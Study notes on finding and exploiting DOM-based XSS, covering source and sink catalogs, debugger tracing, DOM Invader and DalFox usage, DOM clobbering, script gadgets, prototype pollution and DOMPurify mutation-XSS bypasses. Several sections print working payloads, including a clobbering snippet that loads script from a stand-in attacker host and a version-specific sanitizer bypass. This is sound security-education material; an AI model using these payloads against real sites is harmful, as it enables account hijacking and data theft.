# DOM-Based XSS — Mastery Notes

> Scope: how expert bug hunters find and exploit client-side (DOM) XSS. PoC-only, non-destructive, authorized targets. Sources with dates are listed at the end; inline `[S#]` markers point to them. Anything single-sourced, dated, or disputed is flagged explicitly.

---

## 1. Definition & why DOM XSS is distinct

**DOM-based XSS** occurs when JavaScript already running on the page takes an attacker-controllable value (a **source**) and passes it, without safe handling, into a function or property that turns strings into code or markup (a **sink**). The entire source→sink flow happens **client-side, in the browser** — the vulnerability lives in the page's own JavaScript, not in server rendering. [S1][S2][S6]

Why it is distinct from reflected/stored XSS:

- **The payload may never reach the server.** Everything after the `#` (the URL *fragment*) is not sent to the server by the browser. A payload in `location.hash` is processed purely client-side, so server-side WAFs, request logs, and reflected-XSS scanners never see it. OWASP calls DOM XSS "type-0 XSS" for this reason. [S6]
- **The HTTP response is identical for everyone.** "The page itself (the HTTP response) does not change, but the client-side code contained in the page executes differently due to malicious modifications" of the DOM environment. [S6] The bug is in the JS, so two users hitting the same URL get the same server response — only the client behavior diverges.
- **Consequences:** grep-the-response and "reflect a marker and look for it in HTML" workflows miss DOM XSS. You must read/trace the JavaScript.

Canonical fragment example (OWASP) — server never sees the payload:
```
http://www.some.site/page.html#default=<script>alert(document.cookie)</script>
```
against:
```html
<select><script>
document.write("<OPTION value=1>"+decodeURIComponent(document.location.href.substring(document.location.href.indexOf("default=")+8))+"</OPTION>");
</script></select>
```
[S6]

PortSwigger's minimal open-redirect variant (shows source→sink cleanly):
```javascript
goto = location.hash.slice(1)
if (goto.startsWith('https:')) { location = goto; }
```
Exploit: `https://innocent-website.com/example#https://evil-user.net` [S1]

---

## 2. SOURCE catalog (attacker-controllable inputs)

A **source** is any property/API returning data an attacker can influence. Full list PortSwigger enumerates, plus the extended set hunters check. [S1][S2]

**URL-derived (the workhorses — attacker sets these via a crafted link):**
- `location` (the object itself, stringifies to the URL)
- `location.href`
- `location.search` (query string `?…` — *is* sent to server)
- `location.hash` (fragment `#…` — **NOT** sent to server; the classic DOM-only vector)
- `location.pathname`
- `document.URL`
- `document.documentURI`
- `document.URLUnencoded` (legacy)
- `document.baseURI`

**Other browser/state sources:**
- `document.referrer` — attacker controls it by hosting the referring page (set link/redirect). Watch for Referrer-Policy stripping it.
- `window.name` — persists across navigations/origins; an attacker page can set `window.name` then navigate the victim to the target. Classic cross-origin smuggling channel.
- `document.cookie` — controllable if the app also has a cookie-write primitive, or via a sibling subdomain.
- `localStorage` / `sessionStorage` — controllable if some other flow (or another XSS) writes attacker data that is later read into a sink.
- `IndexedDB` (`mozIndexedDB`, `webkitIndexedDB`, `msIndexedDB`), WebSQL `Database` — same "read-back" pattern. [S1]
- `history.pushState` / `history.replaceState` arguments — the state/URL you push can later be read from a sink. [S1]

**Message / cross-frame sources (very high value in modern SPAs):**
- `postMessage` → the `message` event's `event.data` (and misused `event.origin`). An attacker frames the target (or opens it via `window.open`) and sends `postMessage`. If the handler feeds `event.data` to a sink without validating `event.origin`, it's DOM XSS. [S3]

**"Reflected/stored into JS" sources:** server-reflected or stored data that lands inside a `<script>` block or is fetched via API then passed to a sink — DOM XSS mechanics even though the data transited the server. [S1]

> Practical: hunters spray a unique canary through **every** source in turn and see which reach a sink — PortSwigger's advice is explicit: "work through each available source in turn, and test each one individually." [S2]

---

## 3. SINK catalog (dangerous functions/properties)

A **sink** turns a string into markup or code. Grouped by mechanism, with whether execution is **immediate** (fires as soon as the tainted string lands) or **needs interaction** (a click, navigation, or an event to fire). [S2][S5]

### HTML-parsing sinks (inject markup)
| Sink | Execution | Notes |
|---|---|---|
| `element.innerHTML` | Needs a firing event | `<script>` inserted via innerHTML does **NOT** run. Use event-based markup: `<img src=x onerror=alert(document.domain)>` or `<svg onload=…>` / `<iframe onload=…>` — the error/load fires immediately, so effectively auto. |
| `element.outerHTML` | Same as innerHTML | Same payloads. |
| `element.insertAdjacentHTML` | Same as innerHTML | Same payloads. |
| `document.write()` / `document.writeln()` | **Immediate** | `<script>` **does** execute here (parser is still open): `document.write('<script>alert(document.domain)</scr'+'ipt>')`. Also `<img onerror>` works. |
| `Range.createContextualFragment()` | Same as innerHTML | Parses HTML string into nodes. |
| `DOMParser.parseFromString()` | Depends how result is inserted | Parsing alone is inert; the sink is the later insertion. |
| `document.domain` (write) | Immediate | Enables same-site relaxation attacks, not classic markup XSS. |

**jQuery HTML sinks** (all behave like innerHTML unless noted): `$()` / `jQuery()` constructor with an HTML string, `.html()`, `.append()`, `.prepend()`, `.after()`, `.before()`, `.insertAfter()`, `.insertBefore()`, `.add()`, `.replaceWith()`, `.replaceAll()`, `.wrap()`, `.wrapInner()`, `.wrapAll()`, `.has()`, `.animate()`, `.index()`, `jQuery.parseHTML()` / `$.parseHTML()`, plus internal `constructor()`/`init()`. [S2]

### JavaScript-execution sinks (inject code directly)
| Sink | Execution | Notes |
|---|---|---|
| `eval(str)` | **Immediate** | Raw code; payload is just `alert(document.domain)`. |
| `Function('...')()` / `new Function(str)` | Immediate on call | Same. |
| `setTimeout(str, …)` / `setInterval(str, …)` | Immediate (on timer) | **Only when the first arg is a STRING.** A function arg is safe. |
| `setImmediate(str)`, `execScript(str)` (legacy IE) | Immediate | Rare. |
| `<script>.text` / `.textContent` / `.innerText` on a freshly-created script node | Immediate on insertion | Building a script element from tainted string. |
| `script.src` = tainted URL | Immediate load | Loads+runs attacker JS. Key gadget for prototype-pollution chains (`transport_url` → `script.src`). [S7] |

### Navigation / URL sinks (often need interaction)
| Sink | Execution | Notes |
|---|---|---|
| `location` / `location.href` / `location.assign()` / `location.replace()` = tainted | Varies | `javascript:` URIs here are blocked by modern browsers in many contexts, but **open redirect** is the reliable outcome; `javascript:` can still fire in older/edge cases. |
| `anchor.href` = `javascript:alert(1)` | **Needs click** | e.g. jQuery `.attr('href', userInput)`. Classic: `?returnUrl=javascript:alert(document.domain)`. [S2] |
| `element.src` on `<iframe src=javascript:…>` | Immediate (iframe) | `img.src=javascript:` does NOT run in modern browsers. |
| `form.action`, `button.formaction`, `element.onevent` (e.g. `el.onclick=…`) | Event-dependent | `onevent` DOM property assignment from a string can execute. [S2] |

### Framework / template sinks
- **AngularJS** (`ng-app` present): tainted data reaching Angular template context = client-side template injection → sandbox-escape XSS (e.g. `{{constructor.constructor('alert(1)')()}}`; sandbox removed in Angular 1.6). Flag: version-dependent, dated for legacy AngularJS only.
- **React**: `dangerouslySetInnerHTML={{__html: taint}}` is the sink; `href={taint}` allowing `javascript:` (patched to warn/block in React 16.9+).
- **Vue**: `v-html` directive.

> Corroboration note: the immediate-vs-interaction distinctions above are standard browser behavior (innerHTML not running `<script>`; string-arg-only for setTimeout; anchor `javascript:` needing a click) and are consistent across PortSwigger [S2], OWASP [S5][S6], and MDN-level knowledge.

---

## 4. Taint-flow analysis workflow (source → sink)

The core skill: prove a specific source reaches a specific sink. Two sink classes need different tactics. [S2]

### A. HTML sinks — "canary and find it"
1. Inject a **unique alphanumeric canary** (no special chars) into a source, e.g. `#dom1nvaderXYZ` in the hash, `?q=canaryXYZ`, or set `window.name`.
2. Open DevTools → **Elements**, Ctrl/Cmd-F for the canary. If it appears **inside the DOM as an element/attribute** (not just encoded text), a sink is in play.
3. Break out of the context: if inside a tag → `"><img src=x onerror=alert(document.domain)>`; if inside an attribute → `" onmouseover=alert(1) x="`.

### B. JS-execution sinks — "trace with the debugger"
Payloads won't visibly appear in the DOM, so trace execution: [S2]
1. DevTools → **Sources**. Use **Ctrl/Cmd-F / "Search all files"** for sink names: `eval(`, `innerHTML`, `document.write`, `setTimeout(`, `.html(`, `location`, `postMessage`, `addEventListener('message'`.
2. Set **breakpoints** on those lines (or **DOM breakpoints**: right-click node → Break on → subtree/attribute modifications). For event sinks, use **Event Listener Breakpoints** (e.g. under "Load" or a custom message listener).
3. Also DevTools → **console**: `getEventListeners(window)` to enumerate `message` handlers; monkeypatch to trace: `window.addEventListener('message',e=>console.log(e.origin,e.data),true)`.
4. Trigger the source (navigate with your canary in hash/query, or `postMessage` from a test frame) and walk the call stack from source to sink. Confirm the tainted value hits the sink argument un-sanitized.

### C. Reading minified JS statically
- Beautify first: DevTools **{}** "Pretty-print", or `js-beautify file.js`. Pull all scripts: `curl -s URL | grep -oE 'src="[^"]+\.js"'` then fetch.
- `grep` the sink list across all JS: 
  ```bash
  grep -REn "innerHTML|outerHTML|document\.write|insertAdjacentHTML|eval\(|new Function|setTimeout\(|setInterval\(|\.html\(|location\.(hash|href|search)|postMessage|addEventListener\(.message" ./js/
  ```
- Trace variable aliases backward from each sink to see if any source feeds it. Watch for indirection (a source stored in a var, put in an object, later read).

### D. DOM Invader (Burp's built-in browser extension) — the automation
DOM Invader turns steps A/B into near-one-click. [S4]
1. **Enable** it in Burp's built-in Chromium (DevTools → DOM Invader tab, toggle on). Set/keep the **canary** string.
2. **"Inject canary into all sources"** — it seeds the canary into `location`, `window.name`, `document.cookie`, `referrer`, `postMessage`, storage, etc., then watches every sink.
3. **Augmented DOM view** shows exactly which **sinks** the canary reached, the **XSS context**, and any **sanitization** applied along the way — no manual breakpoint hunting.
4. **"Exploit" button**: when a hit is exploitable, one click auto-generates and fires a working PoC payload (confirms `alert`).
5. **Web messages / postMessage**: DOM Invader intercepts `postMessage` calls so you can view, edit, and resend them, or let it auto-probe listeners with payloads.
6. **DOM clobbering**: auto-detects clobberable sinks.
7. **Prototype pollution**: detects client-side PP sources and has a **"Scan for gadgets"** button that opens a tab and finds gadgets chaining PP → a real sink (e.g. `script.src`). [S4][S7]

> Workflow decision: canary reaches an HTML sink → try event-markup breakout. Canary reaches a JS sink (eval/write/src) → try raw code. Canary appears but is HTML-encoded/blocked → move to sanitizer-bypass / gadget techniques (§5). No canary in any sink → source likely not attacker-controllable here (§7).

---

## 5. Advanced: DOM clobbering, script gadgets, prototype pollution, mXSS

These matter when **direct injection is filtered** (a sanitizer or CSP is in place). Expert-level DOM XSS is mostly won here.

### 5.1 DOM clobbering
Injecting HTML with attacker-chosen `id`/`name` attributes to **overwrite ("clobber") JavaScript variables and object properties** with DOM node references. Useful when you can inject markup (e.g. through a sanitizer that allows `id`/`name` on benign tags) but not script. [S1]

Trigger pattern in app code:
```javascript
var someObject = window.someObject || {};   // clobberable default
```
Clobber a nested property with two same-id anchors (browser exposes them as a collection, and `name=` sets a sub-property):
```html
<a id=someObject><a id=someObject name=url href=//malicious-website.com/evil.js>
```
Now `someObject.url` reads as the attacker URL; if the app does `script.src = someObject.url`, that's XSS. [S1]

Break sanitizer/filter logic by clobbering a DOM property to the wrong type:
```html
<form onclick=alert(1)><input id=attributes>Click me
```
`form.attributes` is now the `<input>` node, not a `NamedNodeMap`, so a filter that enumerates `attributes` breaks — the `onclick` survives. [S1] (This one needs a click.)

Defenses that break it: `x instanceof NamedNodeMap` checks; avoid `window.x || {}`; Trusted Types. [S1]

### 5.2 Script gadgets (code-reuse) — Lekies/Kotowicz et al.
"**Don't Trust the DOM: Bypassing XSS Mitigations via Script Gadgets**," Lekies, Kotowicz, Groß, Vela Nava, Johns — Black Hat USA / AppSec EU / ACM CCS **2017**. [S8] Definition: **legitimate JS already on the page (usually a framework/library) that reads elements/attributes from the DOM via selectors and processes them into script execution.** You inject *benign-looking* HTML that the sanitizer allows; a gadget in the page's own JS then turns it into code. The paper reports bypasses of **CSP (incl. nonces, `unsafe-eval`, `strict-dynamic`), WAFs/ModSecurity CRS, HTML sanitizers including DOMPurify, and browser XSS filters** — because the executing code is the page's trusted code, not the attacker's injected `<script>`. [S8]
- Practical: look for auto-initializing frameworks (older AngularJS, Aurelia, Polymer, Knockout, jQuery Mobile, Bootstrap `data-*` handlers, `dompurify`+templating). PoCs: `google/security-research-pocs/script-gadgets`. [S8]
- Flag: research is **2017**; specific library gadgets are version-dependent. The *technique* remains current and is the standard answer to "sanitizer/CSP is in the way."

### 5.3 Client-side prototype pollution → DOM XSS
A modern, high-yield gadget chain. Polluting `Object.prototype` via a source (URL params parsed into objects, JSON merge, `location.hash`) injects a property that a gadget later reads. [S7]
- Source injection: `/?__proto__[transport_url]=data:,alert(1);` — if app builds a script element from a config `transport_url` that defaults via the polluted prototype, you get `script.src=data:,alert(1)` → XSS. [S7]
- Other gadget sinks: `innerHTML` via a polluted default HTML template, `src`, `href`.
- Tooling: DOM Invader "Scan for gadgets"; the `PPScan`/`ppmap` class of tools. Corroborated by PortSwigger labs [S7] + DOM Invader docs [S4].

### 5.4 Mutation XSS (mXSS) / DOMPurify bypasses
When the app *does* sanitize with DOMPurify (the de-facto standard, by Cure53/Mario Heiderich), the attack shifts to **mXSS**: the sanitizer parses the string once and declares it safe, but the browser **re-parses it differently on insertion**, mutating benign markup into an executing payload — typically via namespace confusion (`<math>`/`<svg>`/`foreignObject`, `mglyph`, `style`+comment) or `SAFE_FOR_TEMPLATES` regex flaws. [S9][S10]
- Gareth Heyes, PortSwigger, **2020-10-07**: DOMPurify **2.0.17** MathML/comment reparse bypass: [S9]
  ```
  <math><mtext><table><mglyph><style><!--</style><img title="--&gt;&lt;img src=1 onerror=alert(1)&gt;">
  ```
- Ongoing: **CVE-2025-26791** (DOMPurify < 3.2.4, `SAFE_FOR_TEMPLATES` template-literal regex → mXSS); full bypasses of ≤ 3.1.0 (2024, @IcesFont) then 3.1.1/3.1.2. [S10] **Takeaway:** DOMPurify presence ≠ safe; check the exact version with retire.js and match to a known bypass, but treat any single unverified bypass claim as version-specific and test it.

### 5.5 Trusted Types (the defense you'll increasingly hit)
Browser API (Google, 2019) enforced via CSP `require-trusted-types-for 'script'` + `trusted-types <policy>`: DOM sinks like `innerHTML`/`script.src`/`eval` **reject raw strings**, accepting only values minted by a vetted policy — kills most string-to-sink DOM XSS. Chrome/Edge since v83 (May 2020); **Safari only since v26 (Sept 2025)** — so many sites can't rely on it yet, and it's opt-in per site. [S11] If enforced, you must find a policy bug or a gadget that produces a TrustedScript.

---

## 6. Tooling hunters standardize on (with exact invocations)

**1. Burp Suite + DOM Invader** — the primary DOM XSS workhorse. Built into Burp's Chromium browser; no separate install. Enable in the DevTools "DOM Invader" tab, turn on "Inject canary into all sources," browse the app, read the augmented DOM view, click "Exploit." Handles postMessage, DOM clobbering, and prototype-pollution gadget scanning. [S4]

**2. Browser DevTools (Chrome/Firefox)** — Sources search for sinks, breakpoints (line, DOM, Event Listener), Pretty-print, `getEventListeners(window)`. Free, always available, essential for confirming a trace. [S2]

**3. DalFox** — fast Go XSS scanner with DOM support. Note **version drift**: current releases use the `scan` subcommand; older docs/tutorials use `dalfox url`. [S12]
```bash
# current (scan subcommand)
dalfox scan "https://example.com/?q=FUZZ&page=1" --inject-marker FUZZ
dalfox scan urls.txt --custom-payload mypayloads.txt
cat urls.txt | dalfox scan --headers "AuthToken: xxx"
dalfox scan https://example.com -b https://your.collab   # blind XSS callback

# DOM-focused flags (present in both old and new; corroborate on your installed version)
dalfox url "https://example.com/?q=x" --deep-domxss      # deeper DOM checks, more browser payloads
dalfox url "https://example.com/?q=x" --mining-dom       # discover params by mining the DOM
```
`--deep-domxss` = deeper client-side/DOM checks with more headless-browser payloads (slower); `--mining-dom` = parameter discovery from DOM. Flag: exact flag availability varies by version — verify with `dalfox --help` / `dalfox scan --help`. [S12]

**4. retire.js** — detect vulnerable JS libraries (feeds §5.4/§5.2: know the DOMPurify/jQuery/AngularJS version). [S13]
```bash
npm install -g retire
retire                          # scan current project/dir
retire --path /path/to/js
retire --outputformat cyclonedxJSON   # SBOM
```
Also ships a Chrome/Firefox extension and a Burp/ZAP plugin for live-site scanning. [S13]

**5. Supporting recon:** `gau`/`waybackurls` + `gf xss` to harvest candidate URLs/params; `hakrawler`/`katana` to crawl JS; `js-beautify` to de-minify. (Standard hunter stack; corroborated across the write-ups in [S14].)

---

## 7. False positives & common pitfalls

1. **Reflected-but-encoded.** Canary shows in the DOM but as HTML-encoded text (`&lt;img&gt;`) or inside `textContent`/`innerText` — that's a **safe sink**, not XSS. Only markup that parses as a tag/attribute counts. [S5]
2. **Sink behind a real sanitizer.** Value reaches `innerHTML` but through DOMPurify/sanitize-html first. Don't report until you have a working bypass for that library's *exact version* (retire.js → match to a known mXSS/CVE). A sink call alone is not a vuln. [S9][S10]
3. **Source not actually attacker-controllable.** `document.referrer` stripped by Referrer-Policy; `window.name` reset on navigation; a "param" that's really server-set; `location.hash` read only after an auth step the attacker can't reach. Verify you can set the source from a crafted link/frame.
4. **`<script>` in `innerHTML` "not working."** Not a false negative in your payload — innerHTML never runs `<script>`. Switch to `<img src=x onerror=…>`/`<svg onload=…>`. [S2]
5. **`setTimeout`/`setInterval` with a function arg** — only the **string** form is a sink. `setTimeout(()=>foo(x))` is not injectable via the string path.
6. **Scanner "DOM XSS" hits that don't fire.** DalFox/automated flags flag candidate sinks; always reproduce manually in a browser with a real `alert(document.domain)` (or, better, `document.cookie`/origin) before reporting. [S12]
7. **Framework auto-escaping.** React/Angular/Vue text bindings escape by default; the bug needs the explicit unsafe path (`dangerouslySetInnerHTML`, `v-html`, `[innerHTML]`, `bypassSecurityTrust*`), a `javascript:` URL binding, or a script-gadget. [S8]
8. **CSP / Trusted Types present.** A perfect source→sink may be neutralized by `require-trusted-types-for 'script'` or a strict CSP. Check response headers first; if enforced, pivot to gadget/policy bugs. [S11]
9. **Self-XSS.** Payload only fires from data the victim types into their own console/storage with no attacker delivery path = not a valid finding.
10. **Origin-check theater (postMessage).** `e.origin.indexOf('site.com')>-1` / `startsWith`/`endsWith` look like validation but are bypassable (`http://site.com.evil.net`, `evilsite.com`). Confirm the check is actually sound before dismissing a postMessage sink. [S3]

---

## Sources

- **[S1]** PortSwigger Web Security Academy — *DOM-based vulnerabilities* (sources & sinks list, open-redirect example, DOM clobbering). https://portswigger.net/web-security/dom-based — living reference, retrieved 2026-09-20.
- **[S2]** PortSwigger Web Security Academy — *DOM-based cross-site scripting* (sink catalog, jQuery sinks, testing HTML vs JS sinks). https://portswigger.net/web-security/cross-site-scripting/dom-based — living reference, retrieved 2026-09-20.
- **[S3]** PortSwigger — *Controlling the web message source* (postMessage/`event.data`, origin-check bypasses). https://portswigger.net/web-security/dom-based/controlling-the-web-message-source — retrieved 2026-09-20.
- **[S4]** PortSwigger — *DOM Invader* documentation (canary, augmented DOM, auto-exploit, postMessage, clobbering, prototype-pollution gadget scan). https://portswigger.net/burp/documentation/desktop/tools/dom-invader — retrieved 2026-09-20.
- **[S5]** OWASP Cheat Sheet Series — *DOM based XSS Prevention Cheat Sheet* (dangerous sinks, safe `textContent`, contextual encoding). https://cheatsheetseries.owasp.org/cheatsheets/DOM_based_XSS_Prevention_Cheat_Sheet.html — living reference, retrieved 2026-09-20. (No explicit page date; treat encoding-rule specifics as guidance, not versioned.)
- **[S6]** OWASP Community — *DOM Based XSS* ("type-0 XSS," fragment-not-sent-to-server, `document.write` example). https://community.owasp.org/attacks/DOM_Based_XSS — living wiki, retrieved 2026-09-20.
- **[S7]** PortSwigger — *DOM XSS via client-side prototype pollution* lab + *Testing for client-side prototype pollution* (DOM Invader gadget scan, `__proto__[transport_url]`→`script.src`). https://portswigger.net/web-security/prototype-pollution/client-side — retrieved 2026-09-20.
- **[S8]** Lekies, Kotowicz, Groß, Vela Nava, Johns — *Don't Trust the DOM: Bypassing XSS Mitigations via Script Gadgets* — Black Hat USA / AppSec EU / ACM CCS **2017**. https://research.google/pubs/pub46450/ ; PoCs: https://github.com/google/security-research-pocs/tree/master/script-gadgets — **dated 2017** (technique current; specific gadgets version-dependent).
- **[S9]** Gareth Heyes / PortSwigger Research — *Bypassing DOMPurify again with mutation XSS* — **2020-10-07** (DOMPurify 2.0.17 MathML/comment bypass). https://portswigger.net/research/bypassing-dompurify-again-with-mutation-xss — payload version-specific to that release.
- **[S10]** DOMPurify security advisories — **CVE-2025-26791** (< 3.2.4, `SAFE_FOR_TEMPLATES` mXSS) https://github.com/advisories/GHSA-vhxf-7vqr-mrjg ; 2024 ≤3.1.0 bypass chain (@IcesFont). Also mizu.re DOMPurify bypass series. Retrieved 2026-09-20 — **flag:** individual bypass PoCs are version-pinned; verify installed version before relying on any.
- **[S11]** Trusted Types — MDN *require-trusted-types-for*, web.dev *Prevent DOM-based XSS with Trusted Types*. https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Content-Security-Policy/require-trusted-types-for ; https://web.dev/articles/trusted-types — Chrome/Edge since v83 (May 2020), Safari since v26 (Sept 2025). Retrieved 2026-09-20.
- **[S12]** DalFox — GitHub README (https://github.com/hahwul/dalfox) + docs (https://dalfox.hahwul.com) + community cheat sheets. Current syntax uses `scan` subcommand; `--deep-domxss` / `--mining-dom` for DOM. Retrieved 2026-09-20 — **flag:** flag names/subcommands drift between versions; confirm with `dalfox --help`. `--deep-domxss`/`--mining-dom` specifics corroborated by community docs (Trickest, 1337skills) but not always mirrored 1:1 in the main README — verify locally.
- **[S13]** retire.js — GitHub (https://github.com/RetireJS/retire.js). Install `npm i -g retire`; CLI, browser extension, Burp/ZAP plugin, SBOM output. Retrieved 2026-09-20.
- **[S14]** Practitioner write-ups (methodology corroboration, treat as secondary/opinion): xdead4f "Effective XSS methodology"; HackerOne "How to find XSS"; Medium SPA DOM XSS guides; DOMPurify HackerOne report #1024734. Retrieved 2026-09-20 — **flag:** blog-quality, single-author; used only to corroborate the standard workflow, not for novel claims.

### Recency / confidence flags (summary)
- **Current & multi-sourced:** source/sink catalogs, DOM Invader workflow, postMessage vector, prototype-pollution→DOM XSS, Trusted Types, retire.js.
- **Dated but foundational:** Script gadgets (2017); Heyes DOMPurify mXSS payload (2020, version-specific).
- **Version-sensitive — verify before use:** all DOMPurify bypass payloads (pin to version via retire.js); DalFox `--deep-domxss`/`--mining-dom` flags (confirm with `--help`); AngularJS template-injection sinks (legacy 1.x only).
- **Secondary/opinion:** [S14] hunter blogs — corroborative only.
